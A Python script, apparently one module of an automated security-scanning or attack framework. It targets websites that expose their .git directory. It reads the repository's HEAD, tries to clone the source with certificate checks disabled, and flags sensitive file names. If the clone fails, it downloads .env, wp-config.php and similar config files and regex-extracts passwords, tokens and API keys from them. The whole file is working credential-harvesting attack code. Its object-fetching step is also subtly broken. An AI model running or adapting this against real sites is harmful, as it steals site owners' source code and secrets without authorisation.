"""
git_cloner — .git 泄露时的自动源码恢复
触发条件: source_leak 发现 .git/index 可访问
动作: 用 git-dumper 或逐个下载 .git 对象尝试重建仓库
"""
import sys
import os
import json
import re
import tempfile
import httpx

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from core.utils import build_http_url


def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--db", required=True)
    parser.add_argument("--asset", required=True, help=".git URL (e.g. https://example.com/.git/index)")
    args = parser.parse_args()

    base = "/".join(args.asset.rstrip("/").split("/")[:-1])  # strip /index → /.git
    if not base.endswith("/.git"):
        base = args.asset.rstrip("/")
    if base.endswith("/index"):
        base = base[:-6]

    client = httpx.Client(timeout=10, verify=False, follow_redirects=True)

    # 1. 验证 .git/HEAD 并获取分支
    head_url = f"{base}/HEAD"
    resp = client.get(head_url)
    if not resp or resp.status_code != 200:
        print(json.dumps({"status": "fail", "reason": "HEAD not accessible"}))
        return

    head = resp.text.strip()
    ref = head.replace("ref: ", "")
    if not ref.startswith("refs/"):
        print(json.dumps({"status": "fail", "reason": f"unexpected HEAD: {head[:80]}"}))
        return

    # 2. 下载 objects
    fetch_url = f"{base}/objects/{ref.split('refs/heads/', 1)[-1] if 'refs/heads/' in ref else ref}"
    resp = client.get(fetch_url)
    if not resp or resp.status_code != 200:
        print(json.dumps({"status": "fail", "reason": f"ref not accessible: {ref}"}))
        return

    # 3. 尝试用 git clone 恢复
    import subprocess
    with tempfile.TemporaryDirectory() as tmp:
        os.chdir(tmp)
        result = subprocess.run(
            ["git", "clone", "--no-checkout", base, "repo"],
            capture_output=True, text=True, timeout=60,
            env={**os.environ, "GIT_SSL_NO_VERIFY": "1", "GIT_TERMINAL_PROMPT": "0"}
        )
        if result.returncode == 0 and os.path.exists(f"{tmp}/repo"):
            # 成功！列出文件
            files_result = subprocess.run(
                ["git", "-C", f"{tmp}/repo", "ls-files"],
                capture_output=True, text=True, timeout=30
            )
            files = files_result.stdout.strip().split("\n")[:200]

            # 检查敏感文件
            sensitive = []
            sensitive_patterns = [".env", "config", "password", "secret", "key", "credential",
                                  "database.yml", "settings.py", "application.properties"]
            for f in files:
                fl = f.lower()
                if any(p in fl for p in sensitive_patterns):
                    sensitive.append(f)

            print(json.dumps({
                "status": "ok",
                "ref": ref,
                "action": "git_cloner",
                "repo_url": base,
                "files_count": len(files),
                "sensitive_files": sensitive[:30],
                "summary": f"Git 仓库已恢复: {len(files)} 个文件, 敏感文件: {sensitive[:10]}"
            }, ensure_ascii=False))
        else:
            # 部分恢复：逐个下载已知文件
            known_files = [
                ".env", ".env.example", ".env.local", ".env.production",
                "config/database.yml", "config/application.yml",
                "wp-config.php", "settings.py", "application.properties",
                "appsettings.json", "web.config",
                "docker-compose.yml", "Dockerfile",
                "package.json", "composer.json",
            ]
            found_files = []
            for f in known_files:
                r = client.get(f"{base}/../{f}")
                if r and r.status_code == 200 and len(r.text) > 10:
                    found_files.append(f)
                    # 提取密钥
                    secrets = re.findall(
                        r'(?:password|passwd|secret|key|token|api_key)[\'"]?\s*[:=]\s*[\'"]?([^\s\'"<>&]{6,64})',
                        r.text, re.IGNORECASE
                    )
                    if secrets:
                        found_files[-1] += f" (含密钥: {secrets[0][:20]}...)"

            print(json.dumps({
                "status": "partial",
                "ref": ref,
                "action": "git_cloner",
                "found_files": found_files,
                "summary": f"部分恢复: {len(found_files)} 个配置文件"
            }, ensure_ascii=False))


if __name__ == "__main__":
    main()
